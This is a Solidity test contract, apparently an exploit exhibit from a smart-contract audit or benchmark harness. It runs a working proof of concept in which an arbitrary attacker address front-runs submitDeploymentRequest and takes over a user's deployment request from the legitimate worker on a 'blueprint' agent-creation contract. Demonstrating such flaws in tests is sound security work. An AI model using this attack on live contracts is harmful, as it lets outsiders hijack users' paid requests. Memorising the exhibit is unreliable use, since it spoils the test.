// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_446_L00_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function _createRequest(
        address user,
        bytes32 projectId,
        string memory proposal,
        string memory serverURL
    ) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(
            projectId,
            proposal,
            address(0),
            serverURL,
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = ATTACKER;
        _attacker(attacker);

        // Normal admin configuration and user setup.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(USER, 200e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);

        string memory proposal = "test base64 proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 project1 = keccak256("project1");
        bytes32 project2 = keccak256("project2");

        bytes32 req1 = _createRequest(USER, project1, proposal, serverURL);
        bytes32 req2 = _createRequest(USER, project2, proposal, serverURL);

        // Before attack: a legitimate worker can accept the issued request.
        bytes memory data1 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector,
            project1,
            req1
        );
        vm.prank(WORKER);
        bool okBefore = _probe("workerSubmit", address(blueprint), data1);
        assertTrue(okBefore, "legitimate worker could not submit before attack");

        // Attack: arbitrary attacker picks up the second issued request.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(project2, req2);

        // After attack: a fresh legitimate worker acceptance is blocked.
        bytes memory data2 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector,
            project2,
            req2
        );
        vm.prank(WORKER);
        bool okAfter = _probe("workerSubmit", address(blueprint), data2);
        assertFalse(okAfter, "legitimate worker could still submit after attack");

        (, address pickedBy) = blueprint.requestDeploymentStatus(req2);
        assertEq(pickedBy, attacker, "attacker did not become pickup worker");
    }
}
